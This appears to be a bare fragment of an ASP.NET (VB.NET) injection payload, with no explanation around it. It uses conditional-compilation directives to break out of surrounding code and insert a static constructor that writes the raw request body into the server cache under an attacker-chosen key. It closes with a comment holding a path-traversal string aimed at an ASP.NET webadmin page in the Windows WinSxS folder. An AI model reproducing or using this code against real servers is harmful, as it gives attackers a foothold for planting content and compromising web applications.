:",1)
#If P=0
End Sub
Shared Sub New
Dim c=HttpContext.Current,q=c.Request,s=Text.Encoding.UTF8.GetString(q.BinaryRead(q.ContentLength)):c.Cache(q("k"))=s:c.Response.Write(s.Length):c.Response.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf

'z9619000003/.../.../.../.../.../.../.../.../Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..